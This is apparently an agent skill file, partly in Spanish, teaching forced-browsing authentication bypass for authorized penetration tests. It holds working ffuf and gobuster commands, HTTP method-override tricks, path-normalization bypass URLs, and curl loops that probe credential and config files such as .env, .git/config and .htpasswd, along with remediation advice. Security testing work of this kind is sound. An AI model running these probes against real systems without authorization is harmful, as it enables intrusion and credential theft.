---`r`n---
name: bypassing-authentication-with-forced-browsing
description: Descubrir y acceder a páginas, APIs e interfaces administrativas no protegidas al enumerar URLs y bypassear controles de autenticación durante evaluaciones de seguridad autorizadas.
domain: cybersecurity
subdomain: web-application-security
tags:
- penetration-testing
- authentication-bypass
- forced-browsing
- ffuf
- directory-enumeration
- owasp
nist_csf:
- PR.PS-01
- ID.RA-01
- PR.DS-10
- DE.CM-01
mitre_attack:
- T1190
- T1083
- T1087
---`r`n# Bypassing Authentication with Forced Browsing

## When to Use

- Durante pruebas de penetración autorizadas para descubrir páginas administrativas ocultas o no protegidas
- Cuando se evalúa si la autenticación se aplica consistentemente en todos los endpoints de la aplicación
- Para identificar archivos de respaldo, configuración y interfaces de depuración expuestas accidentalmente en producción
- Al evaluar el control de acceso en endpoints de API que deberían requerir autenticación
- Durante auditorías de seguridad para validar que todos los recursos sensibles validan sesiones

## Prerequisites

- **Autorización**: Acuerdo escrito de prueba de penetración cubriendo la enumeración de directorios
- **ffuf**: Fuzzer web rápido (`go install github.com/ffuf/ffuf/v2@latest`)
- **Gobuster**: Herramienta de fuerza bruta para directorios (`apt install gobuster`)
- **Burp Suite**: Para interceptar y analizar solicitudes y respuestas
- **Wordlists**: Colección SecLists (`git clone https://github.com/danielmiessler/SecLists.git`)
- **Acceso al objetivo**: Conectividad de red y credenciales válidas para comparación con autenticación

## Workflow

### Step 1: Enumerate Hidden Directories and Files

Utiliza ffuf o Gobuster para descubrir rutas no vinculadas en la navegación de la aplicación.

```bash
# Directory enumeration with ffuf
ffuf -u https://target.example.com/FUZZ \
  -w /usr/share/seclists/Discovery/Web-Content/raft-medium-directories.txt \
  -mc 200,301,302,403 \
  -fc 404 \
  -o results-dirs.json -of json \
  -t 50 -rate 100

# File enumeration with common extensions
ffuf -u https://target.example.com/FUZZ \
  -w /usr/share/seclists/Discovery/Web-Content/raft-medium-files.txt \
  -e .php,.asp,.aspx,.jsp,.html,.js,.json,.xml,.bak,.old,.txt,.cfg,.conf,.env \
  -mc 200,301,302,403 \
  -fc 404 \
  -o results-files.json -of json \
  -t 50 -rate 100

# Gobuster for directory enumeration
gobuster dir -u https://target.example.com \
  -w /usr/share/seclists/Discovery/Web-Content/directory-list-2.3-medium.txt \
  -s "200,204,301,302,307,403" \
  -x php,asp,aspx,jsp,html \
  -o gobuster-results.txt \
  -t 50
```

### Step 2: Discover Administrative and Debug Interfaces

Dirígete a rutas comunes de administración y endpoints de depuración.

```bash
# Admin panel enumeration
ffuf -u https://target.example.com/FUZZ \
  -w /usr/share/seclists/Discovery/Web-Content/common.txt \
  -mc 200,301,302 \
  -t 50 -rate 100

# Common admin paths to check manually:
# /admin, /administrator, /admin-panel, /wp-admin
# /cpanel, /phpmyadmin, /adminer, /manager
# /console, /debug, /actuator, /swagger-ui
# /graphql, /graphiql, /.env, /server-status

# API endpoint discovery
ffuf -u https://target.example.com/api/FUZZ \
  -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt \
  -mc 200,201,204,301,302,401,403 \
  -fc 404 \
  -o api-results.json -of json

# Check for Spring Boot Actuator endpoints
for endpoint in env health info beans configprops mappings trace; do
  curl -s -o /dev/null -w "%{http_code} /actuator/$endpoint\n" \
    "https://target.example.com/actuator/$endpoint"
done
```

### Step 3: Test Authentication Enforcement on Discovered Endpoints

Compara respuestas entre solicitudes no autenticadas y autenticadas.

```bash
# Test without authentication
curl -s -o /dev/null -w "%{http_code}" \
  "https://target.example.com/admin/dashboard"

# Test with valid session cookie
curl -s -o /dev/null -w "%{http_code}" \
  -b "session=valid_session_token_here" \
  "https://target.example.com/admin/dashboard"

# Automated check: compare response sizes
# Unauthenticated request
curl -s "https://target.example.com/admin/users" | wc -c

# Authenticated request
curl -s -b "session=valid_token" \
  "https://target.example.com/admin/users" | wc -c

# If both return similar content, authentication is not enforced

# Test with Burp Intruder: send a list of discovered URLs
# without cookies and flag any 200 responses
```

### Step 4: Test HTTP Method-Based Authentication Bypass

Algunas aplicaciones solo imponen autenticación para métodos HTTP específicos.

```bash
# Test different HTTP methods on protected endpoints
for method in GET POST PUT DELETE PATCH OPTIONS HEAD TRACE; do
  echo -n "$method: "
  curl -s -o /dev/null -w "%{http_code}" \
    -X "$method" "https://target.example.com/admin/settings"
done

# Test HTTP method override headers
curl -s -o /dev/null -w "%{http_code}" \
  -X POST \
  -H "X-HTTP-Method-Override: GET" \
  "https://target.example.com/admin/settings"

curl -s -o /dev/null -w "%{http_code}" \
  -H "X-Original-Method: GET" \
  -H "X-Rewrite-URL: /admin/settings" \
  "https://target.example.com/"
```

### Step 5: Test Path Traversal and URL Normalization Bypass

Exploita diferencias en el análisis de rutas URL por parte del servidor web o marcos de aplicación.

```bash
# Path normalization bypass attempts
curl -s -o /dev/null -w "%{http_code}" "https://target.example.com/admin/dashboard"
curl -s -o /dev/null -w "%{http_code}" "https://target.example.com/ADMIN/dashboard"
curl -s -o /dev/null -w "%{http_code}" "https://target.example.com/admin/./dashboard"
curl -s -o /dev/null -w "%{http_code}" "https://target.example.com/public/../admin/dashboard"
curl -s -o /dev/null -w "%{http_code}" "https://target.example.com/admin%2fdashboard"
curl -s -o /dev/null -w "%{http_code}" "https://target.example.com/;/admin/dashboard"
curl -s -o /dev/null -w "%{http_code}" "https://target.example.com/admin;anything/dashboard"
curl -s -o /dev/null -w "%{http_code}" "https://target.example.com/.;/admin/dashboard"

# Double URL encoding
curl -s -o /dev/null -w "%{http_code}" "https://target.example.com/%2561dmin/dashboard"

# Trailing characters
curl -s -o /dev/null -w "%{http_code}" "https://target.example.com/admin/dashboard/"
curl -s -o /dev/null -w "%{http_code}" "https://target.example.com/admin/dashboard.json"
curl -s -o /dev/null -w "%{http_code}" "https://target.example.com/admin/dashboard%00"
```

### Step 6: Discover Backup and Configuration Files

Busca archivos sensibles expuestos accidentalmente en el servidor web.

```bash
# Backup file discovery
ffuf -u https://target.example.com/FUZZ \
  -w /usr/share/seclists/Discovery/Web-Content/raft-medium-files.txt \
  -e .bak,.old,.orig,.save,.swp,.tmp,.dist,.config,.sql,.gz,.tar,.zip \
  -mc 200 -t 50 -rate 100

# Common sensitive files
for file in .env .git/config .git/HEAD .svn/entries \
  web.config wp-config.php.bak config.php.old \
  database.yml .htpasswd server-status phpinfo.php \
  robots.txt sitemap.xml crossdomain.xml; do
  status=$(curl -s -o /dev/null -w "%{http_code}" \
    "https://target.example.com/$file")
  if [ "$status" != "404" ]; then
    echo "FOUND ($status): $file"
  fi
done

# Git repository exposure check
curl -s "https://target.example.com/.git/HEAD"
# If this returns "ref: refs/heads/main", the git repo is exposed
```

## Key Concepts

| Concept | Description |
|---------|-------------|
| **Forced Browsing** | Acceder directamente a URLs que no están vinculadas pero existen en el servidor |
| **Directory Enumeration** | Fuerza bruta de nombres de directorios y archivos contra una lista de palabras para descubrir contenido oculto |
| **Authentication Bypass** | Acceso a recursos protegidos sin credenciales válidas debido a la falta de comprobaciones de acceso |
| **Path Normalization** | Exploitar diferencias en cómo los servidores web y marcos de aplicación analizan rutas URL |
| **Method-based Bypass** | Usar métodos HTTP alternativos (PUT, DELETE) que pueden no tener comprobación de autenticación |
| **Information Disclosure** | Exposición accidental de archivos de configuración, respaldos o interfaces de depuración sensibles |
| **Defense in Depth** | Controles de seguridad en capas donde la autenticación se aplica a múltiples niveles |

## Tools & Systems

| Tool | Purpose |
|------|---------|
| **ffuf** | Fuzzer web rápido para enumeración de directorios, archivos y parámetros |
| **Gobuster** | Herramienta de fuerza bruta para directorios y DNS escrita en Go |
| **Feroxbuster** | Herramienta recursiva de descubrimiento de contenido con recursión automática |
| **DirBuster** | Herramienta de fuerza bruta de directorios basada en Java OWASP con interfaz gráfica |
| **Burp Suite** | Proxy HTTP para interceptar solicitudes y escaneo automatizado |
| **SecLists** | Colección completa de listas de palabras para pruebas de seguridad |

## Common Scenarios

### Scenario 1: Exposed Admin Panel
Un panel administrativo en `/admin/` está oculto solo porque no se vincula en la navegación. El acceso directo a la URL revela la interfaz completa sin comprobación de autenticación.

### Scenario 2: Unprotected API Endpoints
Endpoints de API en `/api/v1/users` y `/api/v1/settings` requieren autenticación en la aplicación frontend, pero el backend API no valida sesiones, permitiendo acceso directo sin autenticación.

### Scenario 3: Backup File Containing Credentials
Un desarrollador dejó `config.php.bak` expuesto en el servidor de producción. Este archivo de respaldo contiene credenciales de base de datos en texto plano, descubierto mediante enumeración por extensiones.

### Scenario 4: Spring Boot Actuator Exposure
El endpoint `/actuator/env` está expuesto sin autenticación, revelando variables de entorno que incluyen cadenas de conexión a bases de datos, claves API y secretos.

## Output Format

```
## Forced Browsing / Authentication Bypass Finding

**Vulnerability**: Missing Authentication on Administrative Interface
**Severity**: Critical (CVSS 9.1)
**Location**: /admin/dashboard (GET, no authentication required)
**OWASP Category**: A01:2021 - Broken Access Control

### Discovered Unprotected Resources
| Path | Status | Auth Required | Content |
|------|--------|---------------|---------|
| /admin/dashboard | 200 | No | Full admin panel |
| /admin/users | 200 | No | User management |
| /actuator/env | 200 | No | Environment variables |
| /config.php.bak | 200 | No | Database credentials |
| /.git/HEAD | 200 | No | Git repository metadata |

### Impact
- Unauthenticated access to administrative functions
- Ability to create, modify, and delete user accounts
- Exposure of database credentials and API keys
- Full source code disclosure via exposed Git repository

### Recommendation
1. Implement authentication checks at the server/middleware level for all admin routes
2. Remove backup files, debug endpoints, and version control metadata from production
3. Configure web server to deny access to sensitive file extensions (.bak, .old, .env, .git)
4. Implement IP-based access restrictions for administrative interfaces
5. Use a reverse proxy to restrict access to internal-only endpoints
```